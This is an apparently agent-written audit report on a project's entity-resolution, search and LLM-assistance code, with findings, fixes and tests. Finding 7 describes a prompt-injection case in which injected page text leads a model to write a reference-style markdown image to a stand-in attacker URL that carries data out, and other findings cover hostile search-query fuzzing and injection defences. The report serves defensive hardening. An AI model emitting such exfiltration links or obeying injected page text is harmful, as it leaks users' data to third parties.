# 14 – Search, analysis and AI assistance

Scope: `webcheck_pro/analysis/` and `webcheck_pro/ai/` (and their tests).

## Tools and references studied

| Reference | What we compared |
|---|---|
| Anthropic Claude API docs (Messages API, structured outputs, refusal fallbacks, model table; skill bundle cached 2026-12-10) | model IDs, `anthropic-version: 2026-10-21` request shape, `output_config.format` JSON-Schema limits, `stop_reason` values (`refusal`, `schema_enforcement_failed`), `fallbacks` model list |
| OpenAI structured outputs (strict `json_schema`) | which schemas strict mode accepts: closed objects, every property in `required` |
| Splink (https://github.com/moj-analytical-services/splink, MIT) | blocking rules, explainable match weights |
| OpenCorporates jurisdiction codes (`gb`, `us_de` …) | registry numbers are only unique per jurisdiction |
| OWASP Top 10 for LLM Applications (https://github.com/OWASP/www-project-top-10-for-large-language-model-applications, CC BY-SA) | LLM01 prompt injection, LLM05 improper output handling (markdown-image exfiltration) |
| SQLite FTS5 / PostgreSQL `tsquery` grammar (from the code in `platform/search.py`; sqlite.org itself is blocked from the sandbox) | MATCH-expression injection (`NEAR`, `^`, column filters, `*`, quotes) |

No code or data was copied from these projects.

## Findings

| # | Severity | Finding | Status |
|---|---|---|---|
| 1 | High | **Entity resolution auto-merged different companies that share a registry number.** `company_number` was treated as a decisive identifier on its own, although the docstring said it was only decisive with the same jurisdiction. Two companies numbered `01234567` in England and in Germany (or in Delaware and California) were merged without review. | **Fixed**: `ERRecord.decisive_ids()` scopes `company_number` by `jurisdiction` (payload `jurisdiction_code` / `jurisdiction` / …) or country; with neither it is not decisive. Values the research adapter already scoped (`GB:123`) compare equal to `123` + country GB. Different jurisdictions are reported as `identifier_not_comparable` instead of a conflict. |
| 2 | High | **Transitive auto-links could join records with conflicting decisive identifiers.** Auto-links were decided pairwise only: A~B (same LEI) is fine, but if B is already in a cluster with C (different LEI), linking a new record via a shared CIK merged clusters holding two LEIs. | **Fixed**: `guard_transitive_links()` replays the auto-links over a union-find of existing clusters and downgrades any link whose merged groups disagree on a decisive scheme to `review` (explained in `features["auto_link_blocked"]`). `resolve_now` reports `auto_link_blocked`. |
| 3 | High | **Structured-output schemas the hosted APIs reject.** Raw schemas were sent unchanged to Anthropic `output_config.format` and OpenAI strict mode, including `maxLength`, `maxItems`, `minimum` and an open map (`additionalProperties: {…}` in the NL-query schema). Both APIs document these as unsupported (Anthropic: 400 or `{}` for maps). | **Fixed**: `jsonutil.provider_schema()` removes the unsupported keywords (still enforced locally by `validate`), closes every object, and returns `None` (send no schema; the prompt and local validation apply) when the schema can't be expressed (open maps; OpenAI strict mode with optional properties). Local OpenAI-compatible servers still get the full schema. |
| 4 | Medium | **`stop_reason: "schema_enforcement_failed"` (Claude Opus 5.6 / Sonnet 5.6) was not handled**: the code returned cut-short or empty JSON as if it were a normal reply. | **Fixed**: the Anthropic provider raises `AIInvalidOutput` (streaming and non-streaming). `nl_to_query` now catches it inside its retry loop. |
| 5 | Medium | **Out-of-date Anthropic model list.** Default model was `claude-opus-5-5`; the server-side refusal `fallbacks` list was missing `claude-opus-5-6` and `claude-sonnet-5-6`. | **Fixed**: default is now `claude-opus-5-6` (needs an org with 30-day data retention; under ZDR set `ai.model = "claude-opus-5-5"`, see config comment); fallbacks list updated. API version `2026-10-21` (no sampling parameters), `max_tokens` ≥ 16000, effort in `output_config` and refusal handling were checked and already matched the docs. |
| 6 | Medium | **Reasoning blocks of local reasoning models broke JSON features and leaked into answers.** DeepSeek-R1 / Qwen3 / QwQ served by Ollama, llama.cpp or vLLM often print `<think>…</think>` before the answer. JSON parsing then always failed (entities, NL query, fact check), and the reasoning text went into summaries. | **Fixed**: `strip_reasoning()` (linear `str.find`, no regex) removes only *leading* `<think>/<thinking>/<reasoning>` blocks; an unclosed one yields empty output (→ "Insufficient evidence"). Applied in `parse_json_object` and `sanitize_output`. |
| 7 | Medium | **Markdown image exfiltration through reference-style images.** `sanitize_output` removed inline images only; `![x][r]` plus `[r]: https://attacker/?d=…` (written by a model following injected page text) would make a Markdown renderer load the URL. Same for `![x](<url with spaces>)`. | **Fixed**: every remaining `![` is neutralised and link reference definitions are turned into plain text. |
| 8 | Low | `max_words` from callers went into prompts unbounded (output size). | **Fixed**: bounded to 20–2000 words (reports 3000); non-integers raise `ValueError`. |
| 9 | Info | **FTS query safety.** A fuzz test of hostile user input (FTS5 keywords such as `NEAR`, `^`, column filters, `*`, quotes, SQL fragments, unbalanced brackets, 3000 random strings) against the analysis search on SQLite found no engine error: the parser turns everything into AST leaves and `platform/search.py` quotes every FTS5 term and sends tsquery input as bound parameters. bm25 weights (title 10, body 1, fields 0.5) and `snippet`/`highlight` with private-use markers that are HTML-escaped were checked and are sound. | No change needed; added as a regression test. PostgreSQL parity not run (no server in the sandbox). |
| 10 | Info | Prompt-injection handling (random-nonce delimiters, control/bidi stripping, delimiter look-alikes neutralised, no tools sent, tool calls never executed, citations validated against stored sources, uncited sentences removed, hallucinated entities rejected unless literally present) was checked and is sound. With no key/model, every LLM feature raises `AINotConfigured`; nothing is simulated. | No change. |

## Changes

- `webcheck_pro/analysis/resolution.py`: `SCOPED_IDENTIFIERS`, `ERRecord.jurisdiction`, `ERRecord.decisive_ids()`, `_comparable_ids()`, `guard_transitive_links()`; blocking keys use scoped identifiers.
- `webcheck_pro/analysis/service.py`: passes the record jurisdiction to resolution, applies the transitive guard, returns `auto_link_blocked`.
- `webcheck_pro/ai/jsonutil.py`: `strip_reasoning()`, `provider_schema()`, input size cap before parsing.
- `webcheck_pro/ai/providers.py`: schema conversion per provider, `schema_enforcement_failed`, fallback model list.
- `webcheck_pro/ai/safety.py`: reasoning removal, reference-image and reference-definition neutralisation.
- `webcheck_pro/ai/service.py`: `_clamp_words`, `nl_to_query` retries on provider-side schema failures.
- `webcheck_pro/ai/config.py`: default Anthropic model `claude-opus-5-6`.

## Tests added

- `tests/improve/test_analysis_resolution.py` (9 tests): scoped registry numbers (different/unknown/same jurisdiction, pre-scoped values, US state registries), global identifiers, transitive guard (chains, existing clusters, consistent chains), and a `resolve_now` integration test on SQLite.
- `tests/improve/test_analysis_ai.py` (15 tests): reasoning stripping, JSON after reasoning, reference-image exfiltration, regex growth, `provider_schema` for every built-in schema, Anthropic request shape for Opus 5.6 (schema, fallbacks, no temperature), open-map schema not sent, `schema_enforcement_failed` (non-streaming and streaming), OpenAI strict schema, NL-query retry, default model, `max_words` bounds, and the hostile-query fuzz test.
- Edited `tests/ai/test_ai_providers.py` (one line: the expected default model).

Results: `tests/ai` 49 passed; `tests/analysis` + new tests 99 passed; research/api tests that touch AI or analysis 8 passed; ReDoS hardening test passed; bandit clean; whole suite collects (1099 tests, 9 deselected).

## Follow-ups (not done)

- Let NL-query filters use structured output on hosted APIs by changing the schema to an array of `{field, value}` items (the open map can't be expressed today, so those requests rely on the prompt).
- Ollama's native `think` option and the separate `reasoning_content` field of OpenAI-compatible servers could be requested/parsed explicitly instead of stripping inline tags.
- Reversible "undo" exists for review merges (`unmerge`); merges propagated to the research store stay permanent by design.
- PostgreSQL search parity should be run in CI with `WCP_TEST_PG_URL`.

## Issues outside my area

- `tests/ai/conftest.py`, `tests/analysis/conftest.py` and `tests/research/conftest.py` are all imported as the module `conftest` (`from conftest import …`). Running two of these directories in one pytest call fails at collection, e.g. `pytest tests/ai tests/analysis` → `ImportError: cannot import name 'FIXTURES' from 'conftest' (tests/analysis/conftest.py)`. Each directory passes on its own.
- During `pytest tests/analysis` something tries to connect to `www.gstatic.com`, `api.fastly.com` and `www.cloudflare.com` (blocked by the sandbox proxy; the tests still pass). Probably a platform/network check on startup; tests should not touch the network.

## Suggested shared-doc updates

- ARCHITECTURE / analysis docs: "`company_number` is decisive only with the same, known jurisdiction (or country); auto-links that would join different values of a decisive identifier go to the review queue."
- AI docs: default Anthropic model is `claude-opus-5-6` (needs 30-day data retention; use `claude-opus-5-5` under ZDR). Local reasoning models are supported: leading `<think>` blocks are removed.

No new dependencies.
